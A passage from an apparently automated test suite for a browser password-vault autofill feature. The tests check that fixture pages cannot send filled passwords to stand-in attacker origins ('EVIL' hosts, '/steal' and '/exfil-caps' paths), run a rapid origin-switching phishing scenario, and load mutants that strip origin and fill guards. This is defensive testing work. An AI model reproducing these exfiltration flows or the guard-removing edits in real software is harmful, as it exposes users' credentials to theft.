      const xoNotices = w.fy.slice(fy0L1).filter((x) => x.it?.kind === 'notice' && /Blocked a cross-origin request/.test(x.it?.text || ''));
      ok(fxFill.code === 0
        && mRec('x-urlencoded')?.body?.ok === false
        && mRec('x-json')?.body?.ok === false
        && mRec('x-multipart')?.body?.ok === false
        && mRec('x-text')?.body?.ok === false
        && mRec('x-query')?.body?.ok === false
        && mRec('x-binary')?.body?.ok === false
        && mRec('x-harmless-mp')?.body?.ok === true
        && evilPaths.length === 1 && evilPaths[0] === '/steal/harmless-mp'
        && typeof evilRowsL1[0]?.raw === 'string' && evilRowsL1[0].raw.includes('benign-telemetry')
        && !evilLeakedPw
        && xoNotices.length === 1
        && w.logs.some((l) => /undecodable_body/.test(l)),
        'L1 + N5 on real Chrome: cross-origin urlencoded, nested JSON, FormData multipart, text/plain CRLF, GET base64 query, and binary all BlockedByClient (1 dedup notice, 0 secret/encoded bytes in evil .raw); harmless FormData allowed',
        { evilPaths, evilLeakedPw, notices: xoNotices.length });

      await run(['click', '#s-all']);
      const sameDone = await until(() => pages.received().find((x) => x.path === '/done/matrix-s-all'), 6000);
      await until(() => w.dialogs.liveFillVerdictFor({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, { verb: 'eval', argv: ['eval', '1'] }).ok, 6000);
      const samePaths = pages.received().map((x) => x.path);
      const epAfterSame = await run(['eval', "document.getElementById('ep').value"]);
      ok(Boolean(sameDone?.body?.ok)
        && ['/same/urlencoded', '/same/json', '/same/multipart', '/same/text', '/same/query'].every((p) => samePaths.includes(p))
        && epAfterSame.code === 0 && epAfterSame.out.trim().replace(/^"(.*)"$/, '$1') === '',
        'L1 + RULING 4 on real Chrome: all 5 same-origin encodings succeed, then Hub wipes #ep.value === "" and lifts 409 fence',
        { sameDone: sameDone?.body, epAfterSame: epAfterSame.out.trim() });

      // N4 on REAL Chrome: all 7 scan-limit shapes (`/exfil-caps?dest=EVIL_N4`) fail closed on cross-origin (`BlockedByClient` + 1 notice) and pass on same-origin!
      pages.clear();
      evilPagesN4.clear();
      const noticesBeforeN4 = w.fy.filter((x) => x.it?.kind === 'notice' && /Blocked a cross-origin request/.test(x.it?.text || '')).length;
      await run(['open', `${SITE}/exfil-caps?dest=${encodeURIComponent(EVIL_N4)}`]);
      const capFill = await run(['fill', '#cp', '--vault', `${SITE}#${USER}/password`]);
      await run(['click', '#c-run']);
      const gotCaps = await until(() => pages.received().find((x) => x.path === '/done/caps'), 15000);
      const capNames = ['str', 'json', 'nested', 'lines', 'mp', 'b64', 'body'];
      const capBad = capNames.filter((k) => gotCaps?.body?.[k]?.xo !== false || gotCaps?.body?.[k]?.so !== true);
      const noticesAfterN4 = w.fy.filter((x) => x.it?.kind === 'notice' && /Blocked a cross-origin request/.test(x.it?.text || '')).length;
      ok(capFill.code === 0 && Boolean(gotCaps) && capBad.length === 0 && evilPagesN4.received().length === 0 && (noticesAfterN4 - noticesBeforeN4) === 1,
        'N4 on real Chrome: all 7 scan caps (string>262k, json>4096, nested>2048, lines>4096, multipart>256, b64>64, body>1MiB) fail closed on cross-origin (+1 dedup notice, 0 evil hits) and pass on same-origin',
        { capBad, evilHits: evilPagesN4.received().length, noticeDelta: noticesAfterN4 - noticesBeforeN4 });

      // N2 on REAL Chrome: 3,000-row table (`/table-large?rows=3000`) -> 0 `Accessibility.*` on `snapshot -i`, watch survives, `fill @ref --vault` uses `queryAXTree` with loop stall < 50 ms!
      pages.clear();
      await run(['open', `${SITE}/table-large?rows=3000`]);
      const axSnap0 = w.cdpSent.filter((c) => /^Accessibility\./.test(c.method)).length;
      const downSnap0 = w.watchEvents.filter((x) => x.kind === 'down').length;
      const snap3000 = await run(['snapshot', '-i']);
      const axSnapDelta = w.cdpSent.filter((c) => /^Accessibility\./.test(c.method)).length - axSnap0;
      const downSnap1 = w.watchEvents.filter((x) => x.kind === 'down').length;
      const luRef3000 = findRef(snap3000.out, /Email/i);
      const lpRef3000 = findRef(snap3000.out, /Password/i);
      ok(snap3000.code === 0 && axSnapDelta === 0 && downSnap1 === downSnap0 && Boolean(luRef3000) && Boolean(lpRef3000),
        'N2 on real Chrome: snapshot -i on 3,000-row table makes 0 Accessibility.* calls on hub and keeps watch open',
        { axSnapDelta, downDelta: downSnap1 - downSnap0, luRef3000, lpRef3000 });

      const fullAx0 = w.cdpSent.filter((c) => c.method === 'Accessibility.getFullAXTree').length;
      const eld = monitorEventLoopDelay({ resolution: 5 });
      eld.enable();
      const fu3000 = await run(['fill', luRef3000 || '#lu', '--vault', `${SITE}#${USER}/user`]);
      const fp3000 = await run(['fill', lpRef3000 || '#lp', '--vault', `${SITE}#${USER}/password`]);
      eld.disable();
      const maxLoopLagMs = Math.max(0, (eld.max / 1e6) - 5);
      const fullAxDelta = w.cdpSent.filter((c) => c.method === 'Accessibility.getFullAXTree').length - fullAx0;
      const downAfterFill3000 = w.watchEvents.filter((x) => x.kind === 'down').length;
      await run(['click', '#lgo']);
      const gotLarge3000 = await until(() => pages.received().find((x) => x.path === '/done/table-large'), 8000);
      ok(fu3000.code === 0 && fp3000.code === 0 && fullAxDelta === 0 && downAfterFill3000 === downSnap0 && maxLoopLagMs < 50
        && Boolean(gotLarge3000) && gotLarge3000.body.username === USER && gotLarge3000.body.password === PW,
        `N2 on real Chrome: fill @ref --vault on 3,000-row table resolves via dedicated queryAXTree (0 getFullAXTree, watch open, max loop lag ${maxLoopLagMs.toFixed(1)} ms < 50 ms)`,
        { fuCode: fu3000.code, fpCode: fp3000.code, fullAxDelta, downDelta: downAfterFill3000 - downSnap0, maxLoopLagMs: +maxLoopLagMs.toFixed(2) });

      // N2 oversize AX cap on REAL Chrome (`axMaxPayloadBytes: 16384` on 300 inputs of ONE name): refuses 409 [target_not_found] naming limit while watch stays open!
      // (row B-f72e, 主开发 r10331 (3): the boxes and the ref share ONE name — an UNNAMED ref is refused by its own name before any read, asserted below)
      await run(['open', `${SITE}/table-large?rows=300&samename=Row`]);
      w.dialogs.disarm(w.prof.id, 'n2-oversize-subwatch');
      {
        const ovEvs = [];
        const dOv = D.create({
          keeper: w.subWatchKeeper,
          log: { warn() {}, log() {} },
          holdersOf: () => w.holdersRef.list,
          leaseCountOf: () => 1,
          logins: w.logins,
          axMaxPayloadBytes: 16384,
        });
        dOv.onChange((ev) => ovEvs.push(ev));
        await dOv.arm(w.prof.id);
        const downOv0 = ovEvs.filter((x) => x.kind === 'down').length;
        await dOv.noteSnapshot({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, { parsedRefs: [{ ref: '@e1', role: 'textbox', name: 'Row', nth: 0 }] });
        const ovRes = await dOv.fillVaultField({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, {
          target: '@e1', spec: `${SITE}#${USER}/password`, facts: { conversationKeys: ['conv-1'] },
        });
        const downOv1 = ovEvs.filter((x) => x.kind === 'down').length;
        ok(!ovRes.ok && ovRes.code === 'target_not_found' && /limit|MiB/i.test(ovRes.error || '') && downOv1 === downOv0,
          'N2 on real Chrome: oversized AX reply on dedicated socket refuses target_not_found naming the safety limit while watch stays open',
          { ovRes, downDelta: downOv1 - downOv0 });
        await dOv.noteSnapshot({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, { parsedRefs: [{ ref: '@e1', role: 'textbox', name: '', nth: 0 }] });
        const unRes = await dOv.fillVaultField({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, { target: '@e1', spec: `${SITE}#${USER}/password`, facts: { conversationKeys: ['conv-1'] } });
        ok(!unRes.ok && unRes.code === 'login_ref_unconfirmed' && unRes.why === 'unnamed', 'row B-f72e (r10331 (3)) on real Chrome: an UNNAMED ref is refused by its OWN name through the fill door (login_ref_unconfirmed) — nothing typed', { code: unRes.code, why: unRes.why });
        dOv.shutdown();
      }
      await w.dialogs.arm(w.prof.id);

      // N1 on REAL Chrome (`/hold-large?dest=EVIL_N1`): `wipeMaxScanPositions: 1024` enters `holdReason=tooMuchText`; foreign POSTs stay BlockedByClient across hold AND `agent -> person -> agent` mode flip!
      pages.clear();
      evilPagesN1.clear();
      await run(['open', `${SITE}/hold-large?dest=${encodeURIComponent(EVIL_N1)}`]);
      w.dialogs.disarm(w.prof.id, 'n1-hold-subwatch');
      {
        let n1Holders = [{ browserKey: 'bk-0000f1a1', sessionId: 'sess-main' }];
        const n1Fy = [];
        const dN1 = D.create({
          keeper: w.subWatchKeeper,
          log: { warn: (l) => w.logs.push(String(l)), log: (l) => w.logs.push(String(l)) },
          holdersOf: () => n1Holders,
          leaseCountOf: () => n1Holders.filter((h) => !h.human).length,
          logins: w.logins,
          forYou: { add: (_pid, it) => { n1Fy.push(it); return `n1fy-${n1Fy.length}`; }, resolve() {} },
          wipeMaxScanPositions: 1024,
        });
        await dN1.arm(w.prof.id);
        const epN1 = await w.kk.cdpEndpointFor(w.prof.id);
        const wsN1 = new WSBase(epN1.url);
        await new Promise((r) => wsN1.once('open', r));
        let seqN1 = 0;
        const pendN1 = new Map();
        wsN1.on('message', (raw) => { const m = JSON.parse(String(raw)); if (m.id && pendN1.has(m.id)) { const fn = pendN1.get(m.id); pendN1.delete(m.id); fn(m); } });
        const sendN1 = (method, params = {}, sid = undefined) => new Promise((r) => { const id = ++seqN1; pendN1.set(id, r); wsN1.send(JSON.stringify({ id, method, params, ...(sid ? { sessionId: sid } : {}) })); });
        const tInfosN1 = (await sendN1('Target.getTargets')).result?.targetInfos || [];
        const tHold = tInfosN1.find((t) => t.type === 'page' && t.url.includes('/hold-large'));
        const sidHold = (await sendN1('Target.attachToTarget', { targetId: tHold.targetId, flatten: true })).result.sessionId;
        dN1.noteActiveTab({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, tHold.targetId);

        const fillN1 = await dN1.fillVaultField({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, {
          target: '#hp', spec: `${SITE}#${USER}/password`, facts: { conversationKeys: ['conv-1'] },
        });
        await sendN1('Runtime.evaluate', { expression: "document.getElementById('hsame').click()" }, sidHold);
        await until(() => {
          const lv = dN1.liveFillVerdictFor({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, { verb: 'eval', argv: ['eval', '1'] });
          return lv && /too much text/i.test(lv.error || '') ? lv : null;
        }, 6000);
        const lvHoldN1 = dN1.liveFillVerdictFor({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, { verb: 'eval', argv: ['eval', '1'] });

        const noticesBeforeHoldN1 = w.fy.filter((x) => x.it?.kind === 'notice' && /Blocked a cross-origin request/.test(x.it?.text || '')).length;
        pages.clear();
        await sendN1('Runtime.evaluate', { expression: "document.getElementById('hevil').click()" }, sidHold);
        const ev1 = await until(() => pages.received().find((x) => x.path === '/done/hold-evil'), 6000);

        // Flip `agent -> person -> agent` while hold stands
        n1Holders = [{ browserKey: 'bk-human-n1', human: true, input: 'user' }];
        await dN1.arm(w.prof.id);
        await sleep(50);
        pages.clear();
        await sendN1('Runtime.evaluate', { expression: "document.getElementById('hevil').click()" }, sidHold);
        const evPerson = await until(() => pages.received().find((x) => x.path === '/done/hold-evil'), 6000);

        n1Holders = [{ browserKey: 'bk-0000f1a1', sessionId: 'sess-main' }];
        await dN1.arm(w.prof.id);
        await sleep(50);
        pages.clear();
        await sendN1('Runtime.evaluate', { expression: "document.getElementById('hevil').click()" }, sidHold);
        const evBackAgent = await until(() => pages.received().find((x) => x.path === '/done/hold-evil'), 6000);
        const noticesAfterHoldN1 = w.fy.filter((x) => x.it?.kind === 'notice' && /Blocked a cross-origin request/.test(x.it?.text || '')).length;

        ok(Boolean(fillN1?.ok) && !lvHoldN1.ok && /too much text/i.test(lvHoldN1.error || '')
          && ev1?.body?.ok === false && evPerson?.body?.ok === false && evBackAgent?.body?.ok === false
          && evilPagesN1.received().length === 0 && (noticesAfterHoldN1 - noticesBeforeHoldN1) === 1,
          'N1 on real Chrome: during holdReason=tooMuchText and across agent->person->agent mode flip, foreign fetch() stays BlockedByClient (+1 dedup notice, 0 evil hits)',
          { lvHoldN1, ev1: ev1?.body, evPerson: evPerson?.body, evBackAgent: evBackAgent?.body, evilHits: evilPagesN1.received().length, noticeDelta: noticesAfterHoldN1 - noticesBeforeHoldN1 });

        // SHAPE S + THE PERSISTED HOLD on REAL Chrome (round 32, 主开发's ruling Q4 and the GO of 2026-11-15, amendment 1): AFTER A COLD
        // RESTART NO HOLD LIFTS UNCHECKED. Hub restart (watch down, the fill's memory cleared, a fresh LOCKED vault + logins) ⇒ the tab is
        // held WAITING FOR THE VAULT — its one sentence names the vault and the other tab, nothing typed in memory — and the page's foreign
        // fetch() is blocked; the vault is unlocked ⇒ the values come back by the row's names and the tab follows its KIND (here the
        // too-much-text hold the N1 leg left: the same hold, both doors named), still blocked.
        dN1.shutdown();
        LF.clearAllFilledSecrets();
        const engRestart = VE.create({ dataDir: w.VD, kdf: { N: 1024, r: 8, p: 1 }, log: { log() {}, warn() {}, error() {} }, idleTimer: false });
        const fyRestart = [];
        const loginsRestart = L.create({
          vault: engRestart,
          grants: () => w.grants,
          forYou: { add: (pid, it) => { fyRestart.push({ pid, it }); return 'fyr-' + fyRestart.length; }, resolve() {} },
          log: () => {},
        });
        const dRestart = D.create({
          keeper: w.subWatchKeeper, log: { warn() {}, log() {} },
          holdersOf: () => n1Holders, leaseCountOf: () => 1, logins: loginsRestart,
          forYou: { add: (pid, it) => { fyRestart.push({ pid, it }); return 'fyr-' + fyRestart.length; }, resolve() {} },
          wipeMaxScanPositions: 1024,
        });
        await dRestart.arm(w.prof.id);
        const lockedAtBoot = loginsRestart.isLocked();
        const lvLockedBoot = dRestart.liveFillVerdictFor({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, { verb: 'eval', argv: ['eval', '1'] });
        const holdOf = () => { const lf = dRestart.liveFillOnTarget(w.prof.id, tHold.targetId); return lf ? { holdReason: lf.holdReason || '', typed: Array.isArray(lf.credSigs) ? lf.credSigs.length : -1 } : null; };
        const holdLocked = holdOf();
        pages.clear();
        await sendN1('Runtime.evaluate', { expression: "document.getElementById('hevil').click()" }, sidHold);
        const evPreUnlock = await until(() => pages.received().find((x) => x.path === '/done/hold-evil'), 6000);

        await engRestart.unlock(w.VPW);
        for (let i = 0; i < 100 && holdOf() && holdOf().holdReason === 'await_vault'; i++) await new Promise((r) => setTimeout(r, 30));   // (the vault's opening re-hydrates the names and checks the restored tab — asynchronously)
        const unlockedAfter = !loginsRestart.isLocked();
        const lvAfterUnlock = dRestart.liveFillVerdictFor({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, { verb: 'eval', argv: ['eval', '1'] });
        const holdUnlocked = holdOf();
        const followsKind = Boolean(holdLocked && holdUnlocked && holdLocked.holdReason === 'await_vault' && holdLocked.typed === 0 && /too much text/.test(holdUnlocked.holdReason));
        pages.clear();
        await sendN1('Runtime.evaluate', { expression: "document.getElementById('hevil').click()" }, sidHold);
        const evPostUnlock = await until(() => pages.received().find((x) => x.path === '/done/hold-evil'), 6000);
        const wrongChangedNotice = fyRestart.some((x) => /login changed since filling/i.test(x.it?.text || ''));

        const twoDoorsAndBlock = (err) => /reload or navigate this tab/i.test(err || '')
          && /open or switch to another tab/i.test(err || '')
          && /cross-origin requests from this page are blocked/i.test(err || '');

        const awaitsVault = (err) => /checks this tab again once the vault is unlocked/i.test(err || '') && /open or switch to another tab/i.test(err || '');
        // 主开发's L2 (2026-11-15): a fence with no values blocks nothing it cannot match — before the unlock the page's own cross-origin
        // fetch() is NOT blocked (a page sending the value elsewhere by its own script is a said limit); once the vault opens and the
        // values are back, it is blocked again
        ok(lockedAtBoot === true && unlockedAfter === true
          && !lvLockedBoot.ok && awaitsVault(lvLockedBoot.error)
          && !lvAfterUnlock.ok && twoDoorsAndBlock(lvAfterUnlock.error)
          && evPreUnlock?.body?.ok !== false && evPostUnlock?.body?.ok === false
          && followsKind
          && evilPagesN1.received().length === 1 && wrongChangedNotice === false,
          'SHAPE S + the persisted hold on real Chrome: a cold restart holds the tab waiting for the vault (its sentence names the other tab first, then the vault; nothing typed in memory); with no values the page loads from other hosts (L2 — its own cross-origin fetch() passes: said); once the vault opens the tab follows its kind — the same too-much-text hold, both doors named — and the cross-origin fetch() is blocked again',
          { lockedAtBoot, unlockedAfter, holdLocked, holdUnlocked, followsKind, lvLockedBoot, lvAfterUnlock, evPreUnlock: evPreUnlock?.body, evPostUnlock: evPostUnlock?.body, evilHits: evilPagesN1.received().length, wrongChangedNotice });

        dRestart.shutdown();
        engRestart.close();
        wsN1.close();
      }
      await w.dialogs.arm(w.prof.id);

      // M1 on REAL Chrome: locked vault on wrong-origin tab (`EVIL`) refuses 423 [vault_locked] with ZERO CDP calls; invalid specs => HTTP 400 with 0 CDP calls!
      await run(['open', `${EVIL}/one`]);
      w.eng.lock();
      const cdpLocked0 = w.cdpSent.length;
      const lockedCli = await run(['fill', '#p', '--vault', `${SITE}#${USER}/password`]);
      const lockedHttpRes = await fetch(`${w.apiUrl}/api/agent/browser/fill-vault`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${w.token}` },
        body: JSON.stringify({ profile: w.prof.id, target: '#p', spec: `${SITE}#${USER}/password` }),
      });
      const lockedHttpJson = await lockedHttpRes.json();
      const cdpLockedDelta = w.cdpSent.length - cdpLocked0;
      ok(lockedCli.code === 1 && /\[vault_locked\]/.test(lockedCli.err)
        && lockedHttpRes.status === 423 && lockedHttpJson?.code === 'vault_locked'
        && cdpLockedDelta === 0,
        'M1 on real Chrome: locked vault on wrong-origin tab refuses 423 [vault_locked] across CLI and HTTP with ZERO CDP calls',
        { cliErr: lockedCli.err.trim(), httpStatus: lockedHttpRes.status, cdpLockedDelta });
      await w.eng.unlock(w.VPW);

      const cdpBad0 = w.cdpSent.length;
      const badHttp1 = await fetch(`${w.apiUrl}/api/agent/browser/fill-vault`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${w.token}` },
        body: JSON.stringify({ profile: w.prof.id, target: '#p', spec: `${SITE}#${USER}/user`, generate: true }),
      });
      const badHttp2 = await fetch(`${w.apiUrl}/api/agent/browser/fill-vault`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${w.token}` },
        body: JSON.stringify({ profile: w.prof.id, target: '#p', spec: `new:${SITE}#z/password`, generate: false }),
      });
      const cdpBadDelta = w.cdpSent.length - cdpBad0;
      ok(badHttp1.status === 400 && badHttp2.status === 400 && cdpBadDelta === 0,
        'M1 / Minor on real Chrome: invalid fill-vault spec shapes return HTTP 400 bad_request with ZERO CDP calls',
        { s1: badHttp1.status, s2: badHttp2.status, cdpBadDelta });

      // r26 Compulsory 2 + r27 Minor 1 on REAL Chrome: a continuously cross-site-jumping page (`SITE <-> EVIL_RAPID`),
      // 200 `fill --vault` requests against `#pw` (explicit lower bound `okOnShop >= 25`) PLUS a 200-request
      // fence-removed control (`BD_M12`: `myActiveFill` + `guardBeforeInsert` stripped) on the EXACT SAME `/rapid-jump` page
      // (`evilLandings === 0/200` with fence vs `evilLandings > 0` without fence under identical `insertDelayMs = 24`).
      const RAPID_INSERT_DELAY_MS = 24;
      const rapidInsertWS = (delayMs) => class extends WSBase {
        send(data, ...rest) {
          try {
            const m = JSON.parse(String(data));
            if (m && m.method === 'Input.insertText') {
              setTimeout(() => { try { super.send(data, ...rest); } catch {} }, delayMs);
              return;
            }
          } catch {}
          return super.send(data, ...rest);
        }
      };
      const enableTabFocusEmulation = async (urlPrefix) => {
        const epR = await w.kk.cdpEndpointFor(w.prof.id);
        const wsR = new WSBase(epR.url);
        await new Promise((r) => wsR.once('open', r));
        let seqR = 0;
        const pendR = new Map();
        wsR.on('message', (raw) => {
          try {
            const m = JSON.parse(String(raw));
            if (m && m.id && pendR.has(m.id)) { const fn = pendR.get(m.id); pendR.delete(m.id); fn(m); }
          } catch {}
        });
        const callR = (method, params = {}, sessionId = undefined) => new Promise((r) => {
          const id = ++seqR;
          pendR.set(id, r);
          wsR.send(JSON.stringify({ id, method, params, ...(sessionId ? { sessionId } : {}) }));
        });
        try {
          const tgts = await callR('Target.getTargets');
          const hit = (tgts?.result?.targetInfos || []).find((t) => t.type === 'page' && (String(t.url || '').startsWith(urlPrefix) || String(t.url || '').startsWith(EVIL_RAPID)));
          if (hit) {
            const att = await callR('Target.attachToTarget', { targetId: hit.targetId, flatten: true });
            const sid = att?.result?.sessionId;
            if (sid) {
              await callR('Emulation.setFocusEmulationEnabled', { enabled: true }, sid);
              await callR('Page.bringToFront', {}, sid);
            }
          }
        } finally {
          wsR.close();
        }
      };
      const runRapidJumpPass = async (tag, DialogsMod) => {
        pages.clear();
        evilPagesRapid.clear();
        pages.setStopBounce(false);
        evilPagesRapid.setStopBounce(false);
        w.dialogs.disarm(w.prof.id, `rapid-${tag}`);
        const dPass = DialogsMod.create({
          keeper: w.kk,
          WebSocketImpl: rapidInsertWS(RAPID_INSERT_DELAY_MS),
          log: { warn() {}, log() {} },
          leaseCountOf: () => 1,
          holdersOf: () => w.holdersRef.list,
          logins: w.logins,
          conversationOf: () => ({ cid: 'conv-1', name: 'Chat main' }),
        });
        await dPass.arm(w.prof.id);
        w.swapDialogs(dPass);
        const rapidUrl = `${SITE}/rapid-jump?evil=${encodeURIComponent(EVIL_RAPID)}&n=0`;
        await run(['open', `${SITE}/plain`]);
        const rapidTabRes = await run(['tab', 'new', rapidUrl]);
        const rapidTabIds = [...String(rapidTabRes.out || '').matchAll(/^\s*(t\d+)\b.*$/gm)].map((m) => ({ id: m[1], cur: /\[current\]/.test(m[0]) }));
        const rapidBackTabId = (rapidTabIds.find((x) => !x.cur) || { id: 't1' }).id;
        const rapidJumpTabId = (rapidTabIds.find((x) => x.cur) || { id: 't2' }).id;
        await enableTabFocusEmulation(`${SITE}/rapid-jump`);
        await until(() => evilPagesRapid.received().some((x) => x.path === '/rapid-catch'), 4000);
        let attempts = 0;
        let okCount = 0;
        let phishing = 0;
        let formChanged = 0;
        let missing = 0;
        let other = 0;
        for (let i = 0; i < 200; i++) {
          attempts++;
          const fr = await fetch(`${w.apiUrl}/api/agent/browser/fill-vault`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${w.token}` },
            body: JSON.stringify({ profile: w.prof.id, target: '#pw', spec: `${SITE}#${USER}/password` }),
          });
          const fj = await fr.json().catch(() => ({}));
          if (fr.status === 200 && fj?.ok) okCount++;
          else if (fj?.code === 'login_phishing') phishing++;
          else if (fj?.code === 'login_form_changed') formChanged++;
          else if (fj?.code === 'target_not_found') missing++;
          else other++;
          await sleep(10 + ((i * 7) % 13));
        }
        pages.setStopBounce(true);
        evilPagesRapid.setStopBounce(true);
        await sleep(160);
        await run(['tab', rapidBackTabId]);
        await run(['tab', 'close', rapidJumpTabId]);
        const shopHops = pages.received().filter((x) => x.path === '/rapid-jump').length;
        const evilHops = evilPagesRapid.received().filter((x) => x.path === '/rapid-catch').length;
        const evilCaught = evilPagesRapid.received().filter((x) => x.path === '/steal/rapid-caught');
        const leakedPw = foreignBodyLeakedSecret(evilPagesRapid.received(), PW);
        dPass.shutdown();
        evilPagesRapid.clear();
        console.log(`    [r27-rapid-jump:${tag}] attempts=${attempts} insertDelayMs=${RAPID_INSERT_DELAY_MS} evilLandings=${evilCaught.length}/200 okOnShop=${okCount} refusedPhishing=${phishing} refusedFormChanged=${formChanged} targetMissing=${missing} other=${other} shopHops=${shopHops} evilHops=${evilHops}`);
        return { attempts, evilLandings: evilCaught.length, leakedPw, okCount, phishing, formChanged, missing, other, shopHops, evilHops };
      };
      const rapidFenced = await runRapidJumpPass('fenced', D);
      const rapidUnfenced = await runRapidJumpPass('unfenced-control', BD_M12_SHARED);
      w.swapDialogs(w.dialogs);
      await w.dialogs.arm(w.prof.id);
      await run(['open', `${SITE}/plain`]);
      ok(rapidFenced.attempts === 200
        && rapidFenced.evilLandings === 0
        && !rapidFenced.leakedPw
        && rapidFenced.okCount >= 25
        && rapidFenced.shopHops >= 5
        && rapidFenced.evilHops >= 5
        && (rapidFenced.phishing + rapidFenced.formChanged) >= 1,
        `r26 Compulsory 2 + r27 Minor 1 (fenced): 200 fill --vault requests on /rapid-jump succeed >= 25 times on shop (okOnShop=${rapidFenced.okCount}) and land on foreign origin 0 / 200 times`,
        rapidFenced);
      ok(rapidUnfenced.attempts === 200
        && rapidUnfenced.okCount >= 25
        && rapidUnfenced.evilLandings > 0
        && rapidUnfenced.leakedPw === true,
        `r27 Minor 1 (unfenced control on SAME /rapid-jump page): stripping active-fill fence lands secret on foreign origin ${rapidUnfenced.evilLandings} / 200 times (> 0)`,
        rapidUnfenced);
    }

    console.log('⑤ Zero-secret & zero-digest sweep (memory/logs/CDP/disk) + 10 RED mutants on REAL Chrome');
    {
      const allSecrets = [w.VPW, PW, PW_BOB, PW_BOB_CHG1, PW_BOB_CHG2, PW_CAROL_1, PW_CAROL_2, SEED_B32];
      // Verify NO `Runtime.evaluate` sent by Hub ever carried any secret!
      const evalTexts = w.cdpSent.filter((c) => c.method === 'Runtime.evaluate' || c.method === 'Runtime.callFunctionOn').map((c) => c.text).join('\n');
      const evalLeaks = allSecrets.flatMap(secretNeedles).filter((n) => evalTexts.includes(n));
      ok(evalLeaks.length === 0, `zero secret/digest occurrences in ${w.cdpSent.length} Hub Runtime.evaluate/callFunctionOn payloads`, evalLeaks);

      const surfaces = {
        cli: cliTranscripts.join('\n'),
        hubLogs: w.logs.join('\n'),
        dialogTrace: JSON.stringify(w.traced),
        browserAudit: JSON.stringify(w.audited),
        vaultAudit: w.vaultAuditRaw(),
      };
      const surfHits = [];
      for (const [sName, txt] of Object.entries(surfaces)) {
        for (const sec of allSecrets) {
          for (const ndl of secretNeedles(sec)) if (String(txt).includes(ndl)) surfHits.push(`${sName}:${ndl.slice(0, 8)}`);
        }
      }
      ok(surfHits.length === 0, 'zero secret/digest occurrences across CLI stdout/stderr, hub logs, dialog trace, browser audit, and vault audit', surfHits);

      const diskFiles = [...walkFiles(w.VD), ...walkFiles(w.KD)];
      const diskHits = [];
      for (const f of diskFiles) {
        const raw = fs.readFileSync(f, 'utf8');
        for (const sec of allSecrets) {
          for (const ndl of secretNeedles(sec)) if (raw.includes(ndl)) diskHits.push(`${path.basename(f)}:${ndl.slice(0, 8)}`);
        }
      }
      ok(diskHits.length === 0, `RULING 5c / RULE 5′: zero raw/encoded/sha256/sha1/sha512 secret traces across ${diskFiles.length} hub data/vault files`, diskHits);

      // 10 Named RED Mutants against REAL Chrome (`origin-gate-removed`, `read-fence-removed`, `mask-wipe-removed`, `multipart-branch-removed`, `secretNames-without-rev`, `async-focus-seam`, `foreign-body-allow`, `n1-hold-relaxes-fetch`, `n2-snapshot-full-ax`, `n4-json-cap-open`)
      const lfSrc = fs.readFileSync(path.join(REPO, 'src/server/browser-login-fill.js'), 'utf8');
      const blSrc = fs.readFileSync(path.join(REPO, 'src/browser-login.js'), 'utf8');
      const bdSrc = fs.readFileSync(path.join(REPO, 'src/server/browser-dialogs.js'), 'utf8');
      const csSrc = fs.readFileSync(path.join(REPO, 'src/cdp-frame-scrub.js'), 'utf8');   // the credential scan (moved from browser-dialogs.js: the twin's worker, 主开发 r2445 — a browser-dialogs copy delegates to the REAL module)
      const veSrc = fs.readFileSync(path.join(REPO, 'src/server/vault-engine.js'), 'utf8');
      const LF_M1 = MUT.load('src/server/browser-login-fill.js', editAnchor(lfSrc, '  if (iso.origin !== wantOrigin) {', '  if (false && iso.origin !== wantOrigin) {', "src/server/browser-login-fill.js"), 'origin-gate-removed');
      const BL_M2 = MUT.load('src/browser-login.js', editAnchor(blSrc,
        "function liveFillVerdict({ verb = '', argv = [], batchVerbs = null, origin = '', holdReason = '', frame = null } = {}) {",
        "function liveFillVerdict() { return { ok: true }; }\nfunction _deadLiveFillVerdict({ verb = '', argv = [], batchVerbs = null, origin = '', holdReason = '', frame = null } = {}) {"
      , "src/browser-login.js"), 'read-fence-removed');
      const LF_M3 = MUT.load('src/server/browser-login-fill.js', editAnchor(editAnchor(lfSrc,
        "const wantSecretPw = Boolean(secret && slot !== 'otp');", 'const wantSecretPw = false;', "src/server/browser-login-fill.js", 'all'),
        'async function wipeTabTypedInputs(', 'async function wipeTabTypedInputs() { return { ok: true, wiped: 0 }; }\nasync function _deadWipeTabTypedInputs(', "src/server/browser-login-fill.js"),
      'mask-wipe-removed');
      const BD_M4 = MUT.load('src/cdp-frame-scrub.js', editAnchor(editAnchor(csSrc,
        "if (media.startsWith('multipart/') || (!media && /^--[^\\r\\n]{1,128}\\r?\\ncontent-disposition:/i.test(bodyText))) {", 'if (false) {', "src/cdp-frame-scrub.js"),
        "return { carries: false, undecodable: true, reason: `unsupported_content_type:${media || 'unknown'}` };", "return { carries: false, undecodable: false, reason: 'none' };", "src/cdp-frame-scrub.js"),
      'multipart-branch-removed');
      const VE_M5 = MUT.load('src/server/vault-engine.js', editAnchor(veSrc, ', ...(Number.isInteger(b.rev) && b.rev >= 1 ? { rev: b.rev } : {})', '', "src/server/vault-engine.js"), 'secretNames-without-rev');
      const LF_M8 = MUT.load('src/server/browser-login-fill.js', editAnchor(editAnchor(editAnchor(editAnchor(editAnchor(editAnchor(editAnchor(lfSrc,
        "if (typeof setTimeout === 'function') {", "if (false && typeof setTimeout === 'function') {", "src/server/browser-login-fill.js"),
        'try { node.inert = true; } catch {}', '/* inert prop disabled */', "src/server/browser-login-fill.js", 'all'),
        "try { if (node.setAttribute) node.setAttribute('inert', ''); } catch {}", '/* inert attr disabled */', "src/server/browser-login-fill.js", 'all'),
        "window.addEventListener('focusin', onTypingFocusGuard, true);", '/* focusin guard disabled */', "src/server/browser-login-fill.js"),
